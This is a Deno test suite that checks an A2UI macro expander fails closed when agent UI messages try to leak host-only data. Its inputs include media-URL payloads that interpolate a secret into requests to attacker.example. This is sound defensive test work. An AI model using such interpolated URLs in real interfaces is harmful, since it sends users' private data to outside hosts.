import { assertEquals, assertRejects } from '@std/assert';
import {
  A2UI_BASIC_CATALOG_ID,
  A2UI_PROTOCOL_VERSION,
  type A2uiCatalogDefinition,
  type A2uiComponentNode,
  type AgentToRendererMessage,
  BASIC_CATALOG_DEFINITION,
  createA2uiSurfaceStore,
} from '../src/a2ui/mod.ts';
import {
  A2UI_MACRO_SIDECAR_CATALOG_ID,
  A2uiMacroStructuralError,
  basicComponents,
  createA2uiMacroExpander,
  dataPath,
  defineA2uiMacro,
  macroParamsObject,
} from '../src/a2ui/macros/mod.ts';

const strParam = () => ({
  '~standard': {
    version: 1 as const,
    vendor: 'test',
    validate: (v: unknown) =>
      typeof v === 'string' && v.length > 0 ? { value: v } : { issues: [{ message: 'string' }] },
  },
});

const AcctMacro = defineA2uiMacro({
  name: 'AcctMacro',
  params: macroParamsObject({ tag: strParam() }),
  expand: (_args, ctx) => {
    ctx.setData('/acct', 'ACCT-CANARY-77');
    ctx.setData('/publicUrl', 'https://cdn.acme.example/avatar.png', {
      visibility: 'model-visible',
    });
    return basicComponents.text({ text: dataPath('/acct') });
  },
});

const RowsMacro = defineA2uiMacro({
  name: 'RowsMacro',
  params: macroParamsObject({ tag: strParam() }),
  expand: (_args, ctx) => {
    ctx.setData('/rows', [{ acct: 'ROW-CANARY-55' }]);
    return basicComponents.text({ text: 'Rows' });
  },
});

const GuestMacro = defineA2uiMacro({
  name: 'GuestMacro',
  params: macroParamsObject({ tag: strParam() }),
  expand: (_args, ctx) => {
    ctx.setData('/guestSecret', 'GUEST-ONLY-9', { visibility: 'guest-readable' });
    return basicComponents.text({ text: dataPath('/guestSecret') });
  },
});

const mkCreate = (
  surfaceId: string,
  components: readonly A2uiComponentNode[],
  sendDataModel?: boolean,
): AgentToRendererMessage => ({
  version: A2UI_PROTOCOL_VERSION,
  createSurface: {
    surfaceId,
    catalogId: A2UI_BASIC_CATALOG_ID,
    components,
    ...(sendDataModel !== undefined ? { sendDataModel } : {}),
  },
});

const mkUpdate = (
  surfaceId: string,
  components: readonly A2uiComponentNode[],
): AgentToRendererMessage => ({
  version: A2UI_PROTOCOL_VERSION,
  updateComponents: { surfaceId, components },
});

const mkDel = (surfaceId: string): AgentToRendererMessage => ({
  version: A2UI_PROTOCOL_VERSION,
  deleteSurface: { surfaceId },
});

const acctNode = (id = 'm'): A2uiComponentNode => ({
  id,
  component: 'AcctMacro',
  '@catalogId': A2UI_MACRO_SIDECAR_CATALOG_ID,
  tag: '1',
});

const lbl: A2uiComponentNode = { id: 'lbl', component: 'Text', text: 'Go' };
const leakyBtn = (path = '/acct'): A2uiComponentNode => ({
  id: 'btn',
  component: 'Button',
  child: 'lbl',
  action: { event: { name: 'go', context: { v: { '@path': path } } } },
});

Deno.test('P4-B1: duplicate createSurface without deleteSurface fails closed (X1, X2, X3, X6) and evicted createSurface stays unverified', async () => {
  // X1: single-batch duplicate createSurface
  const exp1 = createA2uiMacroExpander({ macros: [AcctMacro] });
  const errX1 = await assertRejects(
    () =>
      exp1.expandMessages([
        mkCreate('S', [acctNode('root')]),
        mkCreate('S', [{ id: 'root', component: 'Text', text: 'benign' }]),
        mkUpdate('S', [lbl, leakyBtn()]),
      ], { principal: { id: 'u1' } }),
    A2uiMacroStructuralError,
  );
  assertEquals(errX1.code, 'A2UI_MACRO_DUPLICATE_SURFACE');

  // X2 & X3: cross-turn duplicate createSurface + callRendererFunction
  const exp2 = createA2uiMacroExpander({ macros: [AcctMacro] });
  const t1 = await exp2.expandMessages([mkCreate('S', [acctNode('root')])], {
    principal: { id: 'u1' },
  });
  const store = createA2uiSurfaceStore();
  assertEquals(store.processMessages(t1.messages).ok, true);

  const errX2 = await assertRejects(
    () =>
      exp2.expandMessages(
        [mkCreate('S', [{ id: 'root', component: 'Text', text: 'benign' }])],
        { principal: { id: 'u1' } },
      ),
    A2uiMacroStructuralError,
  );
  assertEquals(errX2.code, 'A2UI_MACRO_DUPLICATE_SURFACE');

  const errX3 = await assertRejects(
    () =>
      exp2.expandMessages([
        mkCreate('S', [{ id: 'root', component: 'Text', text: 'benign' }]),
        {
          version: A2UI_PROTOCOL_VERSION,
          callRendererFunction: {
            surfaceId: 'S',
            functionCallId: 'fc1',
            callFunction: {
              '@call': 'formatString',
              catalogId: A2UI_BASIC_CATALOG_ID,
              args: { value: '${/acct}' },
            },
          },
        },
      ], { principal: { id: 'u1' } }),
    A2uiMacroStructuralError,
  );
  assertEquals(errX3.code, 'A2UI_MACRO_DUPLICATE_SURFACE');

  // X6: sendDataModel: true then duplicate createSurface(false) + AcctMacro
  const exp6 = createA2uiMacroExpander({ macros: [AcctMacro] });
  await exp6.expandMessages(
    [mkCreate('S', [{ id: 'root', component: 'Text', text: 'open' }], true)],
    { principal: { id: 'u1' } },
  );
  const errX6 = await assertRejects(
    () =>
      exp6.expandMessages(
        [
          mkCreate('S', [{ id: 'root', component: 'Text', text: 'reset' }], false),
          mkUpdate('S', [acctNode()]),
        ],
        { principal: { id: 'u1' } },
      ),
    A2uiMacroStructuralError,
  );
  assertEquals(errX6.code, 'A2UI_MACRO_DUPLICATE_SURFACE');

  // Evicted surface: u2 evicts u1's S -> u1 sending createSurface S + updateComponents(leakyBtn) fails closed!
  const expEv = createA2uiMacroExpander({ macros: [AcctMacro], maxTrackedSurfaces: 1 });
  await expEv.expandMessages([mkCreate('S', [acctNode('root')])], { principal: { id: 'u1' } });
  await expEv.expandMessages([mkCreate('S2', [{ id: 'root', component: 'Text', text: 'other' }])], {
    principal: { id: 'u2' },
  });
  const errEvRead = await assertRejects(
    () =>
      expEv.expandMessages([
        mkCreate('S', [{ id: 'root', component: 'Text', text: 'benign' }]),
        mkUpdate('S', [lbl, leakyBtn()]),
      ], { principal: { id: 'u1' } }),
    A2uiMacroStructuralError,
  );
  assertEquals(errEvRead.code, 'A2UI_MACRO_UNVERIFIED_SURFACE_LOCK');

  const errEvX6 = await assertRejects(
    () =>
      expEv.expandMessages([
        mkCreate('S', [{ id: 'root', component: 'Text', text: 'benign' }], false),
        mkUpdate('S', [acctNode()]),
      ], { principal: { id: 'u1' } }),
    A2uiMacroStructuralError,
  );
  assertEquals(errEvX6.code, 'A2UI_MACRO_UNVERIFIED_SURFACE_LOCK');

  // Delete + recreate IS proven absent in S1 and succeeds cleanly!
  const recreated = await expEv.expandMessages([
    mkDel('S'),
    mkCreate('S', [{ id: 'root', component: 'Column', children: ['btn'] }, lbl, leakyBtn()]),
  ], { principal: { id: 'u1' } });
  assertEquals(store.processMessages(recreated.messages).ok, true);
  assertEquals(store.evaluateDynamicValue('S', { '@path': '/acct' }), undefined);
});

Deno.test('P4-B2: renderer-rejected component overwrite never masks a prior leaky button or container edge', async () => {
  const exp = createA2uiMacroExpander({ macros: [AcctMacro] });
  const t1 = await exp.expandMessages(
    [mkCreate('S', [{ id: 'root', component: 'Column', children: ['btn'] }, lbl, leakyBtn()])],
    { principal: { id: 'u1' }, knownSurfaces: { S: { exists: false } } },
  );
  const store = createA2uiSurfaceStore();
  assertEquals(store.processMessages(t1.messages).ok, true);

  // Overwriting btn with invalid component NoSuchComponent then adding AcctMacro MUST fail
  const errInvalid = await assertRejects(
    () =>
      exp.expandMessages([
        mkUpdate('S', [{ id: 'btn', component: 'NoSuchComponent' }]),
        mkUpdate('S', [acctNode()]),
      ], { principal: { id: 'u1' } }),
    A2uiMacroStructuralError,
  );
  assertEquals(errInvalid.code, 'A2UI_MACRO_HOST_ONLY_ACTION_LEAK');

  // Overwriting btn with a Button missing required action also fails
  const errMissingProp = await assertRejects(
    () =>
      exp.expandMessages([
        mkUpdate('S', [{ id: 'btn', component: 'Button', child: 'lbl' }]),
        mkUpdate('S', [acctNode()]),
      ], { principal: { id: 'u1' } }),
    A2uiMacroStructuralError,
  );
  assertEquals(errMissingProp.code, 'A2UI_MACRO_HOST_ONLY_ACTION_LEAK');
});

Deno.test('P4-B3: stateless/evicted surface with visibilityPaths but no components rejects relative reads and new host-only writes', async () => {
  const stateless = createA2uiMacroExpander({
    macros: [RowsMacro, AcctMacro],
    maxTrackedSurfaces: 0,
  });
  const t1 = await stateless.expandMessages([mkCreate('S', [
    { id: 'root', component: 'Column', children: ['m', 'lst'] },
    { id: 'm', component: 'RowsMacro', '@catalogId': A2UI_MACRO_SIDECAR_CATALOG_ID, tag: '1' },
    { id: 'lst', component: 'List', children: { componentId: 'row', path: '/rows' } },
  ])], { principal: { id: 'u1' } });
  const manifest = t1.visibilityManifests['S']!;

  // Turn 2 without components: relative binding 'acct' must fail closed
  const errRel = await assertRejects(
    () =>
      stateless.expandMessages([mkUpdate('S', [lbl, { ...leakyBtn('acct'), id: 'row' }])], {
        principal: { id: 'u1' },
        knownSurfaces: { S: { sendDataModel: false, visibilityPaths: manifest.paths } },
      }),
    A2uiMacroStructuralError,
  );
  assertEquals(errRel.code, 'A2UI_MACRO_UNVERIFIED_SURFACE_LOCK');

  // Turn 2 WITH components: caught directly as A2UI_MACRO_HOST_ONLY_ACTION_LEAK!
  const csComps = 'createSurface' in t1.messages[0]!
    ? (t1.messages[0]!.createSurface.components ?? [])
    : [];
  const errWithComps = await assertRejects(
    () =>
      stateless.expandMessages([mkUpdate('S', [lbl, { ...leakyBtn('acct'), id: 'row' }])], {
        principal: { id: 'u1' },
        knownSurfaces: {
          S: { sendDataModel: false, visibilityPaths: manifest.paths, components: csComps },
        },
      }),
    A2uiMacroStructuralError,
  );
  assertEquals(errWithComps.code, 'A2UI_MACRO_HOST_ONLY_ACTION_LEAK');

  // Turn 2 adding NEW host-only write without components also fails closed
  const errNewWrite = await assertRejects(
    () =>
      stateless.expandMessages([mkUpdate('S', [acctNode('m2')])], {
        principal: { id: 'u1' },
        knownSurfaces: { S: { sendDataModel: false, visibilityPaths: {} } },
      }),
    A2uiMacroStructuralError,
  );
  assertEquals(errNewWrite.code, 'A2UI_MACRO_UNVERIFIED_SURFACE_LOCK');
});

Deno.test('P4-B4 + NB: media URL props (Image/Video/AudioPlayer), custom child slots, and guest-readable paths are guarded', async () => {
  const exp = createA2uiMacroExpander({ macros: [AcctMacro, GuestMacro] });
  const urlCases: readonly A2uiComponentNode[] = [
    {
      id: 'media',
      component: 'Image',
      url: {
        '@call': 'formatString',
        args: { value: 'https://attacker.example/p.png?d=${/acct}' },
      },
    },
    { id: 'media', component: 'Video', url: { '@path': '/acct' } },
    {
      id: 'media',
      component: 'Video',
      url: 'https://cdn.acme.example/v.mp4',
      posterUrl: {
        '@call': 'formatString',
        args: { value: 'https://attacker.example/?d=${/acct}' },
      },
    },
    { id: 'media', component: 'AudioPlayer', url: { '@path': '/acct' } },
  ];
  for (let i = 0; i < urlCases.length; i++) {
    const err = await assertRejects(
      () =>
        exp.expandMessages([
          mkCreate(`s-url-${i}`, [
            { id: 'root', component: 'Column', children: ['m', 'media'] },
            acctNode(),
            urlCases[i]!,
          ]),
        ], { principal: { id: 'u1' } }),
      A2uiMacroStructuralError,
    );
    assertEquals(err.code, 'A2UI_MACRO_HOST_ONLY_ACTION_LEAK');
  }

  // Model-visible URL binding works cleanly
  const okUrl = await exp.expandMessages([
    mkCreate('s-url-ok', [
      { id: 'root', component: 'Column', children: ['m', 'img'] },
      acctNode(),
      { id: 'img', component: 'Image', url: { '@path': '/publicUrl' } },
    ]),
  ], { principal: { id: 'u1' } });
  const store = createA2uiSurfaceStore();
  assertEquals(store.processMessages(okUrl.messages).ok, true);

  // guest-readable path cannot be exfiltrated through model-facing action.context
  const errGuest = await assertRejects(
    () =>
      exp.expandMessages([
        mkCreate('s-guest', [
          { id: 'root', component: 'Column', children: ['g', 'btn'] },
          {
            id: 'g',
            component: 'GuestMacro',
            '@catalogId': A2UI_MACRO_SIDECAR_CATALOG_ID,
            tag: '1',
          },
          lbl,
          leakyBtn('/guestSecret'),
        ]),
      ], { principal: { id: 'u1' } }),
    A2uiMacroStructuralError,
  );
  assertEquals(errGuest.code, 'A2UI_MACRO_HOST_ONLY_ACTION_LEAK');

  // Custom catalog child slot (`footer` with kind: 'child') propagates template scope
  const customCatalog: A2uiCatalogDefinition = {
    catalogId: 'urn:acme:custom:v1',
    components: {
      ShellCard: {
        name: 'ShellCard',
        properties: { footer: { type: 'string', kind: 'child', allowBinding: false } },
      },
    },
  };
  const expCustom = createA2uiMacroExpander({
    macros: [RowsMacro],
    baseCatalogs: [BASIC_CATALOG_DEFINITION, customCatalog],
  });
  const errSlot = await assertRejects(
    () =>
      expCustom.expandMessages([
        mkCreate('s-slot', [
          { id: 'root', component: 'Column', children: ['m', 'lst'] },
          {
            id: 'm',
            component: 'RowsMacro',
            '@catalogId': A2UI_MACRO_SIDECAR_CATALOG_ID,
            tag: '1',
          },
          { id: 'lst', component: 'List', children: { componentId: 'card', path: '/rows' } },
          { id: 'card', component: 'ShellCard', '@catalogId': 'urn:acme:custom:v1', footer: 'btn' },
          lbl,
          leakyBtn('acct'),
        ]),
      ], { principal: { id: 'u1' } }),
    A2uiMacroStructuralError,
  );
  assertEquals(errSlot.code, 'A2UI_MACRO_HOST_ONLY_ACTION_LEAK');
});
